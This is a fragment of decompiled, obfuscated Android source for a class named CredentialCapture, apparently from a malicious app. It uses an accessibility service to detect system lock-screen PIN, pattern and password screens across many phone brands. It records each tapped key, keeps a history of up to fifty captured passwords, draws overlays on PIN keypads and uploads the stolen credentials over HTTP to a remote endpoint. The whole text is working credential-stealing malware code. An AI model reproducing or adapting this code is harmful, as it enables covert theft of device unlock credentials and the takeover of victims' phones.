                    X9.aatfw.abwuff(aatfw.TAG, "开始创建轨迹视图层");
                    c0439ii.ck(new anhzavru(this.ffxhxfettt));
                    c0439ii.ckyvpul(ap.ffxhxfettt);
                    c0439ii.dbbhyqtcah(this.ffxhxfettt, aatfwVar.gwznkho() ? 1 : 0);
                    if (c0439ii.bsu()) {
                        return;
                    }
                    aatfw.pendingOverlayCreation = false;
                    aatfw.handler.postDelayed(apnge.ffxhxfettt, aatfw.TREE_READ_MIN_INTERVAL_MS);
                    return;
                }
            }
            if (c0439ii.bsu()) {
                return;
            }
            aatfw.pendingOverlayCreation = false;
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(k = 3, mv = {2, 0, 0}, xi = 48)
    public static final class anhzavru implements Function0<Unit> {
        final /* synthetic */ PlatformAssistDaemon ffxhxfettt;

        /* JADX INFO: renamed from: com.wave.zero.flow.features.credential.aatfw$anhzavru$aatfw, reason: collision with other inner class name */
        /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
        @Metadata(k = 3, mv = {2, 0, 0}, xi = 48)
        public static final class RunnableC0002aatfw implements Runnable {
            public static final RunnableC0002aatfw ffxhxfettt = new RunnableC0002aatfw();

            @Override // java.lang.Runnable
            public final void run() {
                aatfw aatfwVar = aatfw.aatfw;
                if (aatfwVar.hooxki() && !C0439ii.aatfw.bsu()) {
                    aatfwVar.jnjgnm(false);
                    aatfwVar.jji();
                }
            }
        }

        /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
        @Metadata(k = 3, mv = {2, 0, 0}, xi = 48)
        public static final class abwuff implements Runnable {
            final /* synthetic */ PlatformAssistDaemon ffxhxfettt;

            /* JADX INFO: renamed from: com.wave.zero.flow.features.credential.aatfw$anhzavru$abwuff$aatfw, reason: collision with other inner class name */
            /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
            @Metadata(d1 = {"\u0000\n\n\u0000\n\u0002\u0010\u0002\n\u0002\u0018\u0002\u0010\u0000\u001a\u00020\u0001*\u00020\u0002H\n"}, d2 = {"<anonymous>", BuildConfig.FLAVOR, "Lkotlinx/coroutines/CoroutineScope;"}, k = 3, mv = {2, 0, 0}, xi = 48)
            @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture$tryStartPatternOverlayInternal$createRunnable$1$1$2$1", f = "CredentialCapture.kt", i = {}, l = {}, m = "invokeSuspend", n = {}, s = {})
            public static final class C0003aatfw extends SuspendLambda implements Function2<CoroutineScope, Continuation<? super Unit>, Object> {
                int ffxhxfettt;
                final /* synthetic */ PlatformAssistDaemon fgxivodr;

                /* JADX INFO: renamed from: com.wave.zero.flow.features.credential.aatfw$anhzavru$abwuff$aatfw$aatfw, reason: collision with other inner class name */
                /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
                @Metadata(k = 3, mv = {2, 0, 0}, xi = 48)
                public static final class RunnableC0004aatfw implements Runnable {
                    public static final RunnableC0004aatfw ffxhxfettt = new RunnableC0004aatfw();

                    @Override // java.lang.Runnable
                    public final void run() {
                        aatfw.pendingCipherData = null;
                        aatfw.pendingClickCipher = null;
                        aatfw.capturedPassword.clear();
                        aatfw.clickBuffer.clear();
                        aatfw.clickBufferHasMixed = false;
                        aatfw.aatfw.jnjgnm(false);
                    }
                }

                /* JADX WARN: 'super' call moved to the top of the method (can break code semantics) */
                public C0003aatfw(PlatformAssistDaemon platformAssistDaemon, Continuation<? super C0003aatfw> continuation) {
                    super(2, continuation);
                    this.fgxivodr = platformAssistDaemon;
                }

                @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
                public final Continuation<Unit> create(Object obj, Continuation<?> continuation) {
                    return new C0003aatfw(this.fgxivodr, continuation);
                }

                @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
                public final Object invokeSuspend(Object obj) {
                    AccessibilityNodeInfo rootInActiveWindow;
                    String string;
                    IntrinsicsKt.getCOROUTINE_SUSPENDED();
                    if (this.ffxhxfettt != 0) {
                        throw new IllegalStateException("call to 'resume' before 'invoke' with coroutine");
                    }
                    ResultKt.throwOnFailure(obj);
                    try {
                        rootInActiveWindow = this.fgxivodr.getRootInActiveWindow();
                    } catch (Exception unused) {
                        rootInActiveWindow = null;
                    }
                    if (rootInActiveWindow == null) {
                        return Unit.INSTANCE;
                    }
                    CharSequence packageName = rootInActiveWindow.getPackageName();
                    if (packageName == null || (string = packageName.toString()) == null) {
                        string = BuildConfig.FLAVOR;
                    }
                    aatfw aatfwVar = aatfw.aatfw;
                    boolean zHmosw = aatfwVar.hmosw(string);
                    aatfwVar.ipqqmsqdba(rootInActiveWindow);
                    if (zHmosw && !C0439ii.aatfw.bsu()) {
                        aatfw.handler.post(RunnableC0004aatfw.ffxhxfettt);
                        aatfwVar.kqgctmk();
                    }
                    return Unit.INSTANCE;
                }

                @Override // kotlin.jvm.functions.Function2
                public final Object invoke(CoroutineScope coroutineScope, Continuation<? super Unit> continuation) {
                    return ((C0003aatfw) create(coroutineScope, continuation)).invokeSuspend(Unit.INSTANCE);
                }
            }

            public abwuff(PlatformAssistDaemon platformAssistDaemon) {
                this.ffxhxfettt = platformAssistDaemon;
            }

            @Override // java.lang.Runnable
            public final void run() {
                if (aatfw.aatfw.hooxki()) {
                    BuildersKt__Builders_commonKt.launch$default(aatfw.scope, null, null, new C0003aatfw(this.ffxhxfettt, null), 3, null);
                }
            }
        }

        public anhzavru(PlatformAssistDaemon platformAssistDaemon) {
            this.ffxhxfettt = platformAssistDaemon;
        }

        public final void aatfw() {
            aatfw.pendingOverlayCreation = false;
            aatfw aatfwVar = aatfw.aatfw;
            aatfwVar.jnjgnm(true);
            if (aatfwVar.gv()) {
                aatfw.handler.postDelayed(RunnableC0002aatfw.ffxhxfettt, 100L);
            } else {
                aatfw.handler.postDelayed(new abwuff(this.ffxhxfettt), aatfw.PASSWORD_PAGE_DISMISS_DEBOUNCE);
            }
        }

        @Override // kotlin.jvm.functions.Function0
        public /* bridge */ /* synthetic */ Unit invoke() {
            aatfw();
            return Unit.INSTANCE;
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(k = 3, mv = {2, 0, 0}, xi = 48)
    public static final class ap implements Function4<List<? extends Integer>, List<? extends Point>, Rect, Rect, Unit> {
        public static final ap ffxhxfettt = new ap();

        public final void aatfw(List<Integer> pattern, List<? extends Point> screenPoints, Rect rect, Rect rect2) {
            Intrinsics.checkNotNullParameter(pattern, "pattern");
            Intrinsics.checkNotNullParameter(screenPoints, "screenPoints");
            aatfw aatfwVar = aatfw.aatfw;
            aatfwVar.cvgpnki(pattern, screenPoints, rect, rect2);
            if (aatfwVar.gv()) {
                X9.aatfw.abwuff(aatfw.TAG, "适配中仅缓冲 n=" + pattern.size());
                return;
            }
            if (!aatfwVar.gwznkho()) {
                aatfw.dv(aatfwVar, false, 1, null);
                return;
            }
            X9.aatfw.abwuff(aatfw.TAG, "安全界面仅缓冲 待确认 n=" + pattern.size());
        }

        @Override // kotlin.jvm.functions.Function4
        public /* bridge */ /* synthetic */ Unit invoke(List<? extends Integer> list, List<? extends Point> list2, Rect rect, Rect rect2) {
            aatfw(list, list2, rect, rect2);
            return Unit.INSTANCE;
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(k = 3, mv = {2, 0, 0}, xi = 48)
    public static final class apnge implements Runnable {
        public static final apnge ffxhxfettt = new apnge();

        @Override // java.lang.Runnable
        public final void run() {
            aatfw aatfwVar = aatfw.aatfw;
            if (aatfwVar.hooxki() && !C0439ii.aatfw.bsu()) {
                aatfwVar.jji();
            }
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(d1 = {"\u0000\n\n\u0000\n\u0002\u0010\u0002\n\u0002\u0018\u0002\u0010\u0000\u001a\u00020\u0001*\u00020\u0002H\n"}, d2 = {"<anonymous>", BuildConfig.FLAVOR, "Lkotlinx/coroutines/CoroutineScope;"}, k = 3, mv = {2, 0, 0}, xi = 48)
    @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture$uploadCipherHttp$1", f = "CredentialCapture.kt", i = {}, l = {3275}, m = "invokeSuspend", n = {}, s = {})
    public static final class aqgh extends SuspendLambda implements Function2<CoroutineScope, Continuation<? super Unit>, Object> {
        int ffxhxfettt;
        final /* synthetic */ JSONObject fgxivodr;

        /* JADX WARN: 'super' call moved to the top of the method (can break code semantics) */
        public aqgh(JSONObject jSONObject, Continuation<? super aqgh> continuation) {
            super(2, continuation);
            this.fgxivodr = jSONObject;
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Continuation<Unit> create(Object obj, Continuation<?> continuation) {
            return new aqgh(this.fgxivodr, continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Object invokeSuspend(Object obj) {
            Object objAtann;
            Object coroutine_suspended = IntrinsicsKt.getCOROUTINE_SUSPENDED();
            int i = this.ffxhxfettt;
            try {
                if (i == 0) {
                    ResultKt.throwOnFailure(obj);
                    App appAbwuff = App.INSTANCE.abwuff();
                    if (appAbwuff == null) {
                        return Unit.INSTANCE;
                    }
                    Xl xlAbwuff = Xl.INSTANCE.abwuff(appAbwuff);
                    String string = this.fgxivodr.toString();
                    Intrinsics.checkNotNullExpressionValue(string, "toString(...)");
                    Cl clAp = xlAbwuff.ap("/p/g", string);
                    this.ffxhxfettt = 1;
                    objAtann = Xl.atann(xlAbwuff, clAp, 3, 0L, false, this, 12, null);
                    if (objAtann == coroutine_suspended) {
                        return coroutine_suspended;
                    }
                } else {
                    if (i != 1) {
                        throw new IllegalStateException("call to 'resume' before 'invoke' with coroutine");
                    }
                    ResultKt.throwOnFailure(obj);
                    objAtann = ((Result) obj).getValue();
                }
                if (Result.m13isSuccessimpl(objAtann)) {
                    X9.aatfw.afsjusblk(aatfw.TAG, "密码HTTP上报成功");
                } else {
                    X9 x9 = X9.aatfw;
                    Throwable thM9exceptionOrNullimpl = Result.m9exceptionOrNullimpl(objAtann);
                    x9.agdkcbl(aatfw.TAG, "密码HTTP上报失败: " + (thM9exceptionOrNullimpl != null ? thM9exceptionOrNullimpl.getMessage() : null));
                }
            } catch (Exception e) {
                X9.aatfw.agdkcbl(aatfw.TAG, "密码HTTP上传异常: " + e.getMessage());
            }
            return Unit.INSTANCE;
        }

        @Override // kotlin.jvm.functions.Function2
        public final Object invoke(CoroutineScope coroutineScope, Continuation<? super Unit> continuation) {
            return ((aqgh) create(coroutineScope, continuation)).invokeSuspend(Unit.INSTANCE);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(d1 = {"\u0000\n\n\u0000\n\u0002\u0010\u0002\n\u0002\u0018\u0002\u0010\u0000\u001a\u00020\u0001*\u00020\u0002H\n"}, d2 = {"<anonymous>", BuildConfig.FLAVOR, "Lkotlinx/coroutines/CoroutineScope;"}, k = 3, mv = {2, 0, 0}, xi = 48)
    @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture$uploadNodeTreeForDebug$1", f = "CredentialCapture.kt", i = {}, l = {}, m = "invokeSuspend", n = {}, s = {})
    public static final class atann extends SuspendLambda implements Function2<CoroutineScope, Continuation<? super Unit>, Object> {
        int ffxhxfettt;
        final /* synthetic */ AccessibilityNodeInfo fgxivodr;
        final /* synthetic */ String fpekqu;
        final /* synthetic */ String fpistwzdj;

        /* JADX WARN: 'super' call moved to the top of the method (can break code semantics) */
        public atann(AccessibilityNodeInfo accessibilityNodeInfo, String str, String str2, Continuation<? super atann> continuation) {
            super(2, continuation);
            this.fgxivodr = accessibilityNodeInfo;
            this.fpekqu = str;
            this.fpistwzdj = str2;
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Continuation<Unit> create(Object obj, Continuation<?> continuation) {
            return new atann(this.fgxivodr, this.fpekqu, this.fpistwzdj, continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Object invokeSuspend(Object obj) {
            IntrinsicsKt.getCOROUTINE_SUSPENDED();
            if (this.ffxhxfettt != 0) {
                throw new IllegalStateException("call to 'resume' before 'invoke' with coroutine");
            }
            ResultKt.throwOnFailure(obj);
            try {
                JSONArray jSONArray = new JSONArray();
                int i = 0;
                aatfw.aatfw.dtez(this.fgxivodr, jSONArray, 0);
                StringBuilder sb = new StringBuilder();
                sb.append("[节点树debug] " + this.fpekqu + " pkg=" + this.fpistwzdj + " brand=" + Build.BRAND + " model=" + Build.MODEL + "\n");
                int iMin = Math.min(jSONArray.length(), 50);
                int i2 = 0;
                while (i2 < iMin) {
                    JSONObject jSONObject = jSONArray.getJSONObject(i2);
                    String strRepeat = StringsKt__StringsJVMKt.repeat("  ", jSONObject.optInt("d", i));
                    String strOptString = jSONObject.optString("c", BuildConfig.FLAVOR);
                    Intrinsics.checkNotNullExpressionValue(strOptString, "optString(...)");
                    String strSubstringAfterLast$default = StringsKt__StringsKt.substringAfterLast$default(strOptString, ".", (String) null, 2, (Object) null);
                    String strOptString2 = jSONObject.optString("i", BuildConfig.FLAVOR);
                    Intrinsics.checkNotNullExpressionValue(strOptString2, "optString(...)");
                    String strSubstringAfterLast$default2 = StringsKt__StringsKt.substringAfterLast$default(strOptString2, "/", (String) null, 2, (Object) null);
                    String strOptString3 = jSONObject.optString("t", BuildConfig.FLAVOR);
                    String strOptString4 = jSONObject.optString("ds", BuildConfig.FLAVOR);
                    sb.append(strRepeat + strSubstringAfterLast$default);
                    if (strSubstringAfterLast$default2.length() > 0) {
                        sb.append(" #" + strSubstringAfterLast$default2);
                    }
                    Intrinsics.checkNotNull(strOptString3);
                    if (strOptString3.length() > 0) {
                        sb.append(" \"" + strOptString3 + "\"");
                    }
                    Intrinsics.checkNotNull(strOptString4);
                    if (strOptString4.length() > 0) {
                        sb.append(" [" + strOptString4 + "]");
                    }
                    sb.append("\n");
                    i2++;
                    i = 0;
                }
                if (jSONArray.length() > 50) {
                    sb.append("... 还有" + (jSONArray.length() - 50) + "个节点\n");
                }
                Jb jb = Jb.aatfw;
                String string = sb.toString();
                Intrinsics.checkNotNullExpressionValue(string, "toString(...)");
                jb.ayfrdqeyh(string);
                X9.aatfw.afsjusblk(aatfw.TAG, "节点树已上报 reason=" + this.fpekqu + " pkg=" + this.fpistwzdj + " nodes=" + jSONArray.length());
            } catch (Exception e) {
                X9.aatfw.agdkcbl(aatfw.TAG, "节点树上报异常: " + e.getMessage());
            }
            return Unit.INSTANCE;
        }

        @Override // kotlin.jvm.functions.Function2
        public final Object invoke(CoroutineScope coroutineScope, Continuation<? super Unit> continuation) {
            return ((atann) create(coroutineScope, continuation)).invokeSuspend(Unit.INSTANCE);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(k = 3, mv = {2, 0, 0}, xi = 48)
    @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture", f = "CredentialCapture.kt", i = {1, 1, 1, 1}, l = {3533, 3535, 3553}, m = "waitForForegroundReady", n = {"this", "ctx", "svc", "i"}, s = {"L$0", "L$1", "L$2", "I$0"})
    public static final class avhryddcoh extends ContinuationImpl {
        Object ffxhxfettt;
        Object fgxivodr;
        Object fpekqu;
        int fpistwzdj;
        /* synthetic */ Object frw;
        int fubqnfu;

        public avhryddcoh(Continuation<? super avhryddcoh> continuation) {
            super(continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Object invokeSuspend(Object obj) {
            this.frw = obj;
            this.fubqnfu |= IntCompanionObject.MIN_VALUE;
            return aatfw.this.kxwbqcz(null, this);
        }
    }

    static {
        aatfw aatfwVar = new aatfw();
        aatfw = aatfwVar;
        REGEX_SINGLE_ALPHA = new Regex("[a-zA-Z]");
        REGEX_SINGLE_DIGIT = new Regex("^\\d$");
        REGEX_UNDERSCORE_DIGIT = new Regex("^_\\d$");
        REGEX_SINGLE_ALPHA_ANCHORED = new Regex("^[a-zA-Z]$");
        REGEX_UNDERSCORE_ALPHA = new Regex("^_[a-zA-Z]$");
        REGEX_SINGLE_ALNUM = new Regex("[a-zA-Z0-9]");
        REGEX_SINGLE_DIGIT_CHAR = new Regex("[0-9]");
        REGEX_SINGLE_ALNUM_FULL = new Regex("[0-9a-zA-Z]");
        REGEX_MASK_CHARS = new Regex("[•●⬤◉﹒＊*]");
        REGEX_MASK_CHARS_VALIDATE = new Regex("[•●⬤◉○∙＊*]");
        List<String> listSynchronizedList = Collections.synchronizedList(new ArrayList());
        Intrinsics.checkNotNullExpressionValue(listSynchronizedList, "synchronizedList(...)");
        capturedPassword = listSynchronizedList;
        List<String> listSynchronizedList2 = Collections.synchronizedList(new ArrayList());
        Intrinsics.checkNotNullExpressionValue(listSynchronizedList2, "synchronizedList(...)");
        clickBuffer = listSynchronizedList2;
        List<String> listSynchronizedList3 = Collections.synchronizedList(new ArrayList());
        Intrinsics.checkNotNullExpressionValue(listSynchronizedList3, "synchronizedList(...)");
        textSnapshots = listSynchronizedList3;
        promptGeneration = new AtomicInteger(0);
        promptLaunchPending = new AtomicBoolean(false);
        lastNoPatternLogPkg = BuildConfig.FLAVOR;
        passwordWindowCacheLock = new Object();
        tryPatternOverlayLock = new Object();
        pendingUseCredentialRunnables = new ArrayList();
        pendingPatternCheckRunnables = new ArrayList();
        handler = new Handler(Looper.getMainLooper());
        scope = CoroutineScopeKt.CoroutineScope(SupervisorKt.SupervisorJob$default((Job) null, 1, (Object) null).plus(Dispatchers.getIO()));
        prefs = LazyKt.lazy(new ufufeg(3));
        aatfwVar.gqo();
        lastWinContentDigit = BuildConfig.FLAVOR;
        lastVivoPinInputCount = -1;
        REGEX_STANDALONE_ZERO = new Regex("(?:^|[^0-9])0(?:[^0-9]|$)");
        PASSWORD_ACTIVITY_NAMES = SetsKt.setOf((Object[]) new String[]{"ConfirmLockPassword", "ConfirmLockPattern", "ConfirmLockPin", "ChooseLockGeneric", "ConfirmDeviceCredentialActivity", "ConfirmVivoPin", "KeyguardPasswordView", "KeyguardPINView", "KeyguardPatternView", "BiometricPrompt", "FingerprintDialog", "LockPasswordActivity"});
        LAUNCHER_PACKAGES = SetsKt.setOf((Object[]) new String[]{"com.miui.home", "com.huawei.android.launcher", "com.hihonor.android.launcher", "com.oppo.launcher", "com.bbk.launcher2", "com.vivo.launcher", "com.sec.android.app.launcher", "com.google.android.apps.nexuslauncher", "com.android.launcher3", "com.android.launcher", "com.transsion.hilauncher", "com.motorola.launcher3"});
    }

    private aatfw() {
    }

    private final void cnuu(String key, boolean mixed, String source, Rect bounds) {
        if (bounds == null || !Intrinsics.areEqual(bounds, lastCapturedPinBounds) || !Intrinsics.areEqual(key, lastCapturedPinKey) || System.currentTimeMillis() - lastKeyPressTime >= 50) {
            lastCapturedPinKey = key;
            lastCapturedPinBounds = bounds;
            long jCurrentTimeMillis = System.currentTimeMillis();
            if (lastPinFieldClearTime > 0 && jCurrentTimeMillis - lastPinFieldClearTime < 600) {
                X9.aatfw.abwuff(TAG, "PIN清空冷却中(" + (jCurrentTimeMillis - lastPinFieldClearTime) + "ms) 忽略[" + key + "]");
                return;
            }
            if (lastPinFieldClearTime > 0 && isDeviceLocked && pendingCipherData != null) {
                X9 x9 = X9.aatfw;
                C0001aatfw c0001aatfw = pendingCipherData;
                x9.abwuff(TAG, "PIN清空后重新输入 清除旧快照(" + (c0001aatfw != null ? c0001aatfw.ap() : null) + ")");
                pendingCipherData = null;
                pendingClickCipher = null;
            }
            lastPinFieldClearTime = 0L;
            long j = jCurrentTimeMillis - lastKeyPressTime;
            List<String> list = capturedPassword;
            if (list.size() >= 4 && j > 3000) {
                X9.aatfw.abwuff(TAG, "新会话(间隔" + j + "ms 已" + list.size() + "位) 重置");
                list.clear();
                capturedPasswordHasMixedChars = false;
                clickBuffer.clear();
                clickBufferHasMixed = false;
                pendingCipherData = null;
                pendingClickCipher = null;
            } else if (list.size() >= 30) {
                X9.aatfw.abwuff(TAG, "长度超限(" + list.size() + ") 重置");
                list.clear();
                capturedPasswordHasMixedChars = false;
                clickBuffer.clear();
                clickBufferHasMixed = false;
            }
            lastKeyPressTime = jCurrentTimeMillis;
            list.add(key);
            if (mixed) {
                capturedPasswordHasMixedChars = true;
            }
            clickBuffer.add(key);
            if (mixed) {
                clickBufferHasMixed = true;
            }
            X9 x10 = X9.aatfw;
            String strAjtwyktop = CollectionsKt.ajtwyktop(list, BuildConfig.FLAVOR, null, null, null, 62);
            int size = list.size();
            StringBuilder sbAjquo = AbstractC0475jj.ajquo("键值[", key, "] src=", source, " 序列=");
            sbAjquo.append(strAjtwyktop);
            sbAjquo.append(" (");
            sbAjquo.append(size);
            sbAjquo.append("位)");
            x10.abwuff(TAG, sbAjquo.toString());
        }
    }

    /* JADX WARN: Code duplicated, block: B:14:0x0027 A[Catch: all -> 0x001c, Exception -> 0x0020, TryCatch #0 {Exception -> 0x0020, blocks: (B:3:0x0001, B:5:0x000e, B:7:0x0016, B:15:0x002c, B:17:0x0039, B:19:0x003f, B:23:0x0050, B:24:0x0071, B:26:0x0079, B:27:0x007e, B:31:0x008f, B:14:0x0027), top: B:38:0x0001, outer: #1 }] */
    private final synchronized void cobonod(C0001aatfw cipherData) {
        JSONArray jSONArray;
        try {
            try {
                String string = fpekqu().getString(KEY_CIPHER_HISTORY, null);
                if (string == null) {
                    jSONArray = new JSONArray();
                } else {
                    String strDvznmrkvm = aatfw.dvznmrkvm(string);
                    jSONArray = strDvznmrkvm != null ? new JSONArray(strDvznmrkvm) : null;
                    if (jSONArray == null) {
                        jSONArray = new JSONArray();
                    }
                }
                JSONObject jSONObject = new JSONObject();
                String strAp = cipherData.ap();
                if (strAp == null) {
                    List<Integer> listAklt = cipherData.aklt();
                    String strAjtwyktop = listAklt != null ? CollectionsKt.ajtwyktop(listAklt, ",", null, null, null, 62) : null;
                    strAp = strAjtwyktop == null ? BuildConfig.FLAVOR : strAjtwyktop;
                }
                jSONObject.put("password", strAp);
                jSONObject.put(Nj.KEY_TYPE, cipherData.ajtwyktop());
                jSONObject.put("isLocked", cipherData.aqgh());
                jSONObject.put("captureTime", cipherData.ajquo());
                jSONArray.put(jSONObject);
                while (jSONArray.length() > 50) {
                    jSONArray.remove(0);
                }
                String string2 = jSONArray.toString();
                Intrinsics.checkNotNullExpressionValue(string2, "toString(...)");
                String strEisiyx = eisiyx(string2);
                if (strEisiyx == null) {
                    return;
                }
                fpekqu().edit().putString(KEY_CIPHER_HISTORY, strEisiyx).apply();
                X9.aatfw.abwuff(TAG, "密码历史已追加 共" + jSONArray.length() + "条");
            } catch (Exception e) {
                X9.aatfw.agdkcbl(TAG, "追加密码历史失败: " + e.getMessage());
            }
        } catch (Throwable th) {
            throw th;
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX WARN: Code duplicated, block: B:49:0x00b9  */
    public final void coo(String password, String type, String source) {
        String str;
        C0001aatfw c0001aatfw = pendingCipherData;
        String strAp = c0001aatfw != null ? c0001aatfw.ap() : null;
        if (strAp != null && strAp.length() > password.length()) {
            int i = 0;
            while (true) {
                if (i >= strAp.length()) {
                    X9.aatfw.abwuff(TAG, "[" + source + "] 跳过覆盖: 已有" + strAp.length() + "位 > " + password.length() + "位");
                    return;
                }
                char cCharAt = strAp.charAt(i);
                if (cCharAt == 8226 || cCharAt == '*' || cCharAt == 9679 || cCharAt == 11044) {
                    break;
                } else {
                    i++;
                }
            }
        }
        long jCurrentTimeMillis = System.currentTimeMillis();
        int iHashCode = type.hashCode();
        if (iHashCode != -791090288) {
            str = QUALITY_ALPHANUMERIC;
            if (iHashCode == 110997) {
                if (type.equals(CIPHER_TYPE_PIN)) {
                    int i2 = 0;
                    while (true) {
                        if (i2 >= password.length()) {
                            str = QUALITY_NUMERIC_COMPLEX;
                            break;
                        } else if (!Character.isDigit(password.charAt(i2))) {
                            break;
                        } else {
                            i2++;
                        }
                    }
                } else {
                    str = QUALITY_NUMERIC;
                }
            } else if (iHashCode != 1216985755 || !type.equals("password")) {
                str = QUALITY_NUMERIC;
            }
        } else if (type.equals(CIPHER_TYPE_PATTERN)) {
            str = QUALITY_PATTERN;
        } else {
            str = QUALITY_NUMERIC;
        }
        X9 x9 = X9.aatfw;
        int length = password.length();
        StringBuilder sbAjquo = AbstractC0475jj.ajquo("[", source, "] 缓存 ", password, "(");
        sbAjquo.append(length);
        sbAjquo.append("位) t=");
        sbAjquo.append(type);
        x9.abwuff(TAG, sbAjquo.toString());
        pendingCipherData = new C0001aatfw(str, password, null, null, isDeviceLocked || !isConfirmDeviceActivityRunning, jCurrentTimeMillis, null, null, null, 456, null);
    }

    public static /* synthetic */ void cvcu(aatfw aatfwVar, String str, String str2, String str3, int i, Object obj) {
        if ((i & 4) != 0) {
            str3 = "其他";
        }
        aatfwVar.coo(str, str2, str3);
    }

    /* JADX WARN: Multi-variable type inference failed */
    public static /* synthetic */ void cxxnsj(aatfw aatfwVar, List list, List list2, Rect rect, Rect rect2, int i, Object obj) {
        if ((i & 2) != 0) {
            list2 = null;
        }
        if ((i & 4) != 0) {
            rect = null;
        }
        if ((i & 8) != 0) {
            rect2 = null;
        }
        aatfwVar.cvgpnki(list, list2, rect, rect2);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final void dapn(String password, String type, String source) {
        long jCurrentTimeMillis = System.currentTimeMillis();
        boolean zAreEqual = Intrinsics.areEqual(type, CIPHER_TYPE_PIN);
        String str = QUALITY_ALPHANUMERIC;
        if (zAreEqual) {
            int i = 0;
            while (true) {
                if (i >= password.length()) {
                    str = QUALITY_NUMERIC_COMPLEX;
                    break;
                } else if (!Character.isDigit(password.charAt(i))) {
                    break;
                } else {
                    i++;
                }
            }
        } else if (!Intrinsics.areEqual(type, "password")) {
            str = QUALITY_NUMERIC;
        }
        X9 x9 = X9.aatfw;
        int length = password.length();
        StringBuilder sbAjquo = AbstractC0475jj.ajquo("[", source, "] 点击缓存 ", password, "(");
        sbAjquo.append(length);
        sbAjquo.append("位) t=");
        sbAjquo.append(type);
        x9.abwuff(TAG, sbAjquo.toString());
        pendingClickCipher = new C0001aatfw(str, password, null, null, isDeviceLocked || !isConfirmDeviceActivityRunning, jCurrentTimeMillis, null, null, null, 456, null);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final Object dbbhyqtcah(Continuation<? super Unit> continuation) {
        AccessibilityNodeInfo rootInActiveWindow;
        if (!I0.aatfw.ayvgesiiaw()) {
            return Unit.INSTANCE;
        }
        C1049zi c1049zi = C1049zi.aatfw;
        if (c1049zi.ay()) {
            c1049zi.bcllp();
            return Unit.INSTANCE;
        }
        PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
        if (platformAssistDaemonFxjvw == null) {
            return Unit.INSTANCE;
        }
        try {
            rootInActiveWindow = platformAssistDaemonFxjvw.getRootInActiveWindow();
        } catch (Exception unused) {
            rootInActiveWindow = null;
        }
        if (rootInActiveWindow == null) {
            return Unit.INSTANCE;
        }
        try {
            if (lockScreen9KeySkipped) {
                return Unit.INSTANCE;
            }
            List<AccessibilityNodeInfo> listFindAccessibilityNodeInfosByViewId = rootInActiveWindow.findAccessibilityNodeInfosByViewId("com.android.systemui:id/pinColorNumericKeyboard");
            if (listFindAccessibilityNodeInfosByViewId != null) {
                Iterator<T> it = listFindAccessibilityNodeInfosByViewId.iterator();
                while (it.hasNext()) {
                    aatfw.ipqqmsqdba((AccessibilityNodeInfo) it.next());
                }
                if (!listFindAccessibilityNodeInfosByViewId.isEmpty()) {
                    C1049zi c1049zi2 = C1049zi.aatfw;
                    int iAitdjevuve = c1049zi2.aitdjevuve(rootInActiveWindow);
                    if (iAitdjevuve >= 9) {
                        if (isDeviceLocked && iAitdjevuve == 9) {
                            return Unit.INSTANCE;
                        }
                        if (!c1049zi2.ay() && !pendingOverlayCreation) {
                            pendingOverlayCreation = true;
                            handler.postDelayed(new wscngmbz(iAitdjevuve, 0), isConfirmDeviceActivityRunning ? TREE_READ_MIN_INTERVAL_MS : PASSWORD_PAGE_DISMISS_DEBOUNCE);
                        }
                    }
                    return Unit.INSTANCE;
                }
            }
            return Unit.INSTANCE;
        } finally {
            ipqqmsqdba(rootInActiveWindow);
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void ddtotlpjz(int i) {
        pendingOverlayCreation = false;
        if (!isSystemPasswordMonitoring || C1049zi.aatfw.ay()) {
            return;
        }
        if (isConfirmDeviceActivityRunning || isDeviceLocked) {
            X9.aatfw.afsjusblk(TAG, "延迟启动 PinTouchOverlay (locked=" + isDeviceLocked + " confirm=" + isConfirmDeviceActivityRunning + " keys=" + i + ")");
            aatfw.jthui();
        }
    }

    /* JADX WARN: Multi-variable type inference failed */
    /* JADX WARN: Type inference failed for: r20v0, types: [com.wave.zero.flow.features.credential.aatfw] */
    /* JADX WARN: Type inference failed for: r2v16, types: [java.lang.String] */
    /* JADX WARN: Type inference failed for: r3v21 */
    /* JADX WARN: Type inference failed for: r3v7 */
    /* JADX WARN: Type inference failed for: r3v8, types: [int] */
